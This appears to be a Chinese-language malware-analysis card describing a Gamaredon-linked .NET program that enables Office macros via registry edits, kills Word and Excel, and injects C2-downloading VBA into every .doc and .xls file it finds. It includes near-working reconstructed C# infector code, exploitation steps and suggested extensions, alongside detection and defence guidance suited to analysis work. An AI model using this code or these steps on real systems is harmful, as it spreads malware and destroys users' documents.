---
id: code-analysis-reverse-windows-dotnet-office-document-macro-infector
title: .NET 文档感染器：批量开 Office 宏安全注册表 + 遍历磁盘用 Word/Excel COM 自动化给 doc/xls 注入下载宏实现蠕虫式传播
type: scenario
domain: code-analysis
path: code-analysis/reverse/windows
technique: dotnet-office-document-macro-infector
tags:
- windows
- malware
- dotnet
- office
- vba
- macro
- file-infector
- worm
- propagation
- com-interop
- persistence
- gamaredon
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1205
  verified_at: '2026-12-14T02:10:09+08:00'
  notes: 已对照原文与全部42张截图核对：Office10-16注册表开宏、磁盘遍历过滤、杀进程、复制删除回写、COM注入宏均与截图一致；IndexOffice.vbs写入路径已按截图修正为启动目录；回写文件名多空格仅原文文字描述，截图未完全确认；未执行样本
url: /docs/code-analysis/reverse/windows/code-analysis-reverse-windows-dotnet-office-document-macro-infector/
draft: false
kb_aliases:
- 宏病毒感染器
- Office 文档感染
- 文档批量注入宏
- AccessVBOM/VBAWarnings 批量开启
- Word Excel COM 自动化注入宏
- Gamaredon 文档感染模块
---

## 一句话结论

.NET 程序先用 `Registry.SetValue` 把 `HKCU\Software\Microsoft\Office\<10–16>.0\{Word,Excel}\Security` 的 `VBAWarnings` 与 `AccessVBOM` 全部置 1，再枚举所有磁盘：非系统盘整盘递归、系统盘只扫用户 Downloads 与桌面，跳过 Program Files/Windows/System32/Programs/回收站/`~` 短名目录与系统属性文件，对 `.doc/.docx/.xls/.xlsx` 先强杀运行超过 10 秒的 WINWORD/EXCEL，把原文件复制到 `%LocalAppData%` 后删除原件，再用 Word/Excel COM 自动化把随包的 wordMacros.txt/ExcelMyMacros.txt 宏写进文档 VBA 工程并回写原目录，实现“打开任何被感染文档即执行宏”的蠕虫式传播；注入的宏再改注册表、按主机名+磁盘序列号从 C2 拉取载荷，并建伪装成 Word.Downloads/Word.Documents 的计划任务。

## 原理

- **为什么要先改注册表**：`HKCU\Software\Microsoft\Office\<ver>\Word\Security` 与 `Excel\Security` 下，`VBAWarnings` 控制宏启用策略（置 1 = 启用所有宏、不提示），`AccessVBOM` 控制“信任对 VBA 工程对象模型的访问”（置 1 后程序化访问 `VBProject` 不被拒绝）。两者都置 1 后，宏无提示运行且 COM 自动化可以改写任意文档的 VBA 工程——这是批量感染的前提；程序按 k=10..16 循环拼 `<k>.0\{Word,Excel}` 四个键，覆盖常见 Office 版本。
- **为什么用 Office COM 自动化**：Word/Excel 的 Interop 接口可创建不可见 Application（Word 用 CLSID `000209FF-0000-0000-C000-000000000046`），打开文档后：Word 分支直接取 `VBProject.VBComponents.Item(1)`（ThisDocument）`CodeModule.AddFromString` 写入宏；Excel 分支先遍历 `VBComponents` 用 `DeleteLines(1, CountOfLines)` 清空各模块，再向 `Item(1)` `AddFromString`，最后 `SaveAs` 回写。注入的是合法 VBA 工程内容，Word/Excel 打开文档时按 `Document_Open`/`WorkBook_Open` 自动执行。
- **为什么先杀进程**：文档被 Word/Excel 打开时文件被占用，复制/覆盖会失败；程序在注入前遍历进程，把启动超过 10 秒的 `EXCEL`/`WINWORD` Kill 掉，保证文件可写。
- **遍历范围**：`DriveInfo.GetDrives()` 枚举所有盘；非系统盘整盘递归（覆盖 U 盘/移动硬盘/数据盘，是跨机传播的关键面）；系统盘只处理 `C:\Users\<user>\Downloads` 与桌面。递归时跳过 Program Files、Program Files (x86)、System32、Programs、`C:\Windows\`、含 `~` 的短名目录、Recycle 回收站以及 System 属性文件，只处理 `.doc/.docx/.xls/.xlsx`。
- **复制-删除-回写**：命中目标文档后复制到 `%LocalAppData%\<name>.<ext>`，删除原文件；COM 打开副本注入宏后 `SaveAs` 回原目录（原文描述回写文件名为原名多一个空格）。原文件先消失、再以带宏版本出现，普通用户不易察觉。
- **注入宏的行为**：`Document_Open`/`WorkBook_Open` 里再次 RegWrite 当前 Office 版本（`Application.Version`）的 `AccessVBOM`/`VBAWarnings`=1 维持环境；按 `http://<C2>/<ComputerName>_<Serial>/post.php` 逐主机 URL 下载载荷（ADODB.Stream 落 TXT → XOR → EXE）；在 `%AppData%\Microsoft\Windows\Start Menu\Programs\Startup` 下写 `IndexOffice.vbs`（原文文字称 `%AppData%\Microsoft\Office`；截图代码构造的是启动目录路径，计划任务 /tr 指向 `%AppData%\Microsoft\Office\IndexOffice.vbs`），该 VBS 用 `schtasks /Create /SC MINUTE` 创建两个伪装成 Office 组件的计划任务（Word.Downloads 每 12 分钟、Word.Documents 每 15 分钟）后自删。
- **字符串混淆**：.NET 样本把注册表路径、CLSID、扩展名等以“冒号分隔的十六进制 ASCII”硬编码，运行时用 `BatJwAK()`（按 `:` 拆分后 `int.Parse(..., AllowHexSpecifier)` 转 char）还原；另有大量下划线垃圾串在循环里 `Replace` 掉。静态扫描看不到明文，但注册表/进程/文件行为链清晰。
- **为什么有效**：不依赖漏洞，纯 COM 自动化与注册表修改；U 盘/共享盘上的文档被带到其他机器打开即触发宏（目标机宏策略未锁死时），形成类似宏病毒的传播；本机注册表改动让宏不再弹“启用内容”提示。

## 触发条件

- .NET 程序在 Windows 上以当前用户权限运行（HKCU 可写；对目标盘符有读写权限）。
- 目标机安装 Word/Excel（COM 组件可用），随包的 Interop/Office DLL 能加载。
- 磁盘上存在未被加密、未被占用、非系统属性的 `.doc/.docx/.xls/.xlsx`。
- 注册表 Office Security 键未被组策略锁定（`AccessVBOM`/`VBAWarnings` 可写）。

## 利用步骤

1. 启动后遍历 k=10..16，对 `HKCU\Software\Microsoft\Office\<k>.0\{Word,Excel}\Security` 写 `VBAWarnings=1`、`AccessVBOM=1`。
2. 做一段 π 级数计算的耗时延时（反沙箱/拖慢分析）后枚举 `DriveInfo.GetDrives()`。
3. 对每个就绪磁盘：非系统盘递归整盘；系统盘处理 `C:\Users\<user>\Downloads` 与 Desktop。
4. 目录递归中过滤系统目录/系统属性文件，命中目标扩展名时：
   a. Kill 运行超过 10 秒的 EXCEL/WINWORD；
   b. 复制到 `%LocalAppData%\<name>.<ext>`，删除原文件；
   c. 用 Word/Excel COM 打开副本，注入对应宏文本（Word 写 ThisDocument；Excel 清空模块后写入）；
   d. `SaveAs` 回原目录（原文：原名加空格），关闭应用。
5. 被感染文档被打开时执行宏：改注册表 → 按主机名+序列号下载载荷 → 释放 IndexOffice.vbs 建 Word.Downloads/Word.Documents 计划任务。

## PoC

按样本行为重写的伪代码（路径与文本用占位，未执行）：

```csharp
// 1) 开宏：覆盖 Office 10–16
for (int v = 10; v < 17; v++)
    foreach (string app in new[] { "Word", "Excel" })
        using (var k = Registry.CurrentUser.CreateSubKey(
            $@"Software\Microsoft\Office\{v}.0\{app}\Security")) {
            k.SetValue("VBAWarnings", 1);
            k.SetValue("AccessVBOM", 1);
        }

// 2) 遍历：非系统盘整盘；系统盘 Downloads + Desktop
foreach (DriveInfo d in DriveInfo.GetDrives()) {
    if (!d.IsReady) continue;
    if (d.Name != @"C:\") Walk(d.Name);
    else {
        Walk($@"C:\Users\{Environment.UserName}\Downloads");
        Walk(Environment.GetFolderPath(Environment.SpecialFolder.DesktopDirectory));
    }
}
// Walk 内：跳过 Program Files/Windows/System32/Programs/Recycle/~ 与 System 属性，只取 .doc/.docx/.xls/.xlsx

// 3) 杀占用进程 + 复制 + COM 注入
foreach (var p in Process.GetProcesses())
    if ((p.ProcessName == "EXCEL" || p.ProcessName == "WINWORD")
        && (DateTime.Now - p.StartTime).TotalMilliseconds > 10000) p.Kill();

string copy = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                           Path.GetFileNameWithoutExtension(doc), ext);
File.Copy(doc, copy, true); File.Delete(doc);

var word = (Microsoft.Office.Interop.Word.Application)Activator.CreateInstance(
    Type.GetTypeFromCLSID(new Guid("000209FF-0000-0000-C000-000000000046")));
word.Visible = false;
var d2 = word.Documents.Open(copy);
d2.VBProject.VBComponents.Item(1).CodeModule.AddFromString(wordMacroText);
d2.SaveAs(originalDirPath);          // 回写原目录（原文：原名加空格）
d2.Close(); word.Quit();
```

说明：Excel 分支为遍历 `VBComponents` 逐个 `DeleteLines` 后向 `Item(1)` `AddFromString`；宏文本来自随 SFX 分发的 wordMacros.txt/ExcelMyMacros.txt（`Environment.CurrentDirectory` 读取）。

## 变体与关联

- 投递面：单文档远程模板注入见 [[pentest-initial-access-office-remote-template-dotm-macro]]；本卡是“批量感染本机与移动盘文档”的传播面。
- 宏内利用 AccessVBOM 改自身 VBProject 的做法见 [[pentest-initial-access-vba-selfmodify-accessvbom-vbproject-staged-shellcode]]；本卡由外部 .NET 程序借 Office COM 做同样的事，攻击面从“宏自改写”扩展到“程序改写任意文档”。
- 同类遍历磁盘的感染器：WinRAR 命令行感染 exe/rar 的蠕虫见 [[code-analysis-reverse-windows-winrar-cli-file-infector-worm]]；快捷方式/U 盘蠕虫见 [[pentest-c2-removable-drive-worm-nodrives-shortcut-infection]]。
- 伪装成更新组件的计划任务见 [[pentest-persistence-googleupdatetaskmachineqc-chrome-updater-scheduled-task]] 一类卡；本卡注入宏的 IndexOffice.vbs 用 Word.Downloads/Word.Documents 任务名。
- 变体：可直接用 Open XML SDK 写 vbaProject.bin 而不依赖 Office COM；目标扩展名可扩到 .docm/.xlsm/.pptm；也可感染 Normal.dotm 让所有新文档带宏。
- 边界：目标未装 Office、AccessVBOM 被组策略锁定、宏被完全禁用/受保护视图、文档加密或受 IRM 保护、文件被占用且进程杀不掉时感染失败。

## 检测与防御

- 检测：`HKCU\Software\Microsoft\Office\*\*\Security` 的 `VBAWarnings`/`AccessVBOM` 被批量置 1；非 Office 父进程创建不可见 WINWORD/EXCEL 实例；WINWORD/EXCEL 被强杀；短时间内大量 `.doc/.xls` 被改写且文件名尾部出现空格；`%LocalAppData%` 出现文档副本后原件消失；启动目录/Office 目录出现 IndexOffice.vbs；计划任务 Word.Downloads/Word.Documents；出站请求路径含 `<主机名>_<序列号hex>`。
- 防御：组策略锁定 `AccessVBOM=0`、`VBAWarnings=2/4`（禁用并提示/禁用所有宏）；ASR 规则阻止 Office 创建子进程与 COM 自动化；受保护视图；移动介质接入扫描与只读策略；监控 Office 安全注册表键与文档完整性。
- 响应：从备份恢复被感染文档、重置 Office Security 键、清理 Word.Downloads/Word.Documents 任务与启动目录 VBS、封禁 C2。
